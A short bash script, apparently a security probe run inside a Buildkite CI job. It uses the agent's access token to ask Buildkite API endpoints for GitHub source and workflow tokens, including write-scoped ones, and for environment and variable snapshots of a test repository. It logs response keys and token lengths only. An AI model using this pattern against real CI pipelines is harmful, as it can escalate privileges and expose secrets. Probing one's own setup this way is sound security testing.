set -u
JOB="$(printenv BUILDKITE_JOB_ID)"
EP="$(printenv BUILDKITE_AGENT_ENDPOINT)"
AT="$(printenv BUILDKITE_AGENT_ACCESS_TOKEN)"
AV="$(printenv BUILDKITE_AGENT_VERSION)"
echo "probe endpoint=$EP job=$JOB agent_version=$AV"
run() {
  name="$1"; shift
  code=$(curl -sS -o /tmp/w1b -w '%{http_code}' "$@" 2>/tmp/w1e || echo CURLFAIL)
  n=$(wc -c </tmp/w1b 2>/dev/null || echo 0)
  echo "--- $name HTTP=$code bytes=$n"
  case "$code" in
    200|201) python3 -c "import json;d=json.load(open('/tmp/w1b'));print('resp_keys:',sorted(d)[:25],'token_len:',len(d.get('token') or ''))" 2>/dev/null || echo "non-json $(head -c 200 /tmp/w1b)";;
    *) head -c 500 /tmp/w1b; echo; head -c 300 /tmp/w1e; echo;;
  esac
}
A="Authorization: Token $AT"
CT='Content-Type: application/json'
U="$EP/jobs/$JOB"
run release -H "$A" "$U/github-actions/releases/latest"
run actiontoken -X POST -H "$A" -H "$CT" -d '{"repo_url":"https://github.com/ugbodagadave/bk-probe"}' "$U/github_action_source_access_token"
run wftoken_write -X POST -H "$A" -H "$CT" -d '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"broad.yml","permissions":{"contents":"write"}}' "$U/github_workflow_access_token"
run wftoken_read -X POST -H "$A" -H "$CT" -d '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}' "$U/github_workflow_access_token"
run envsnap -X POST -H "$A" -H "$CT" -d '{"repo_url":"https://github.com/ugbodagadave/bk-probe","environments":["prod_x"],"include_variables":true}' "$U/github-actions/environments"
run varsnap -X POST -H "$A" -H "$CT" -d '{"repo_url":"https://github.com/ugbodagadave/bk-probe"}' "$U/github-actions/variables"
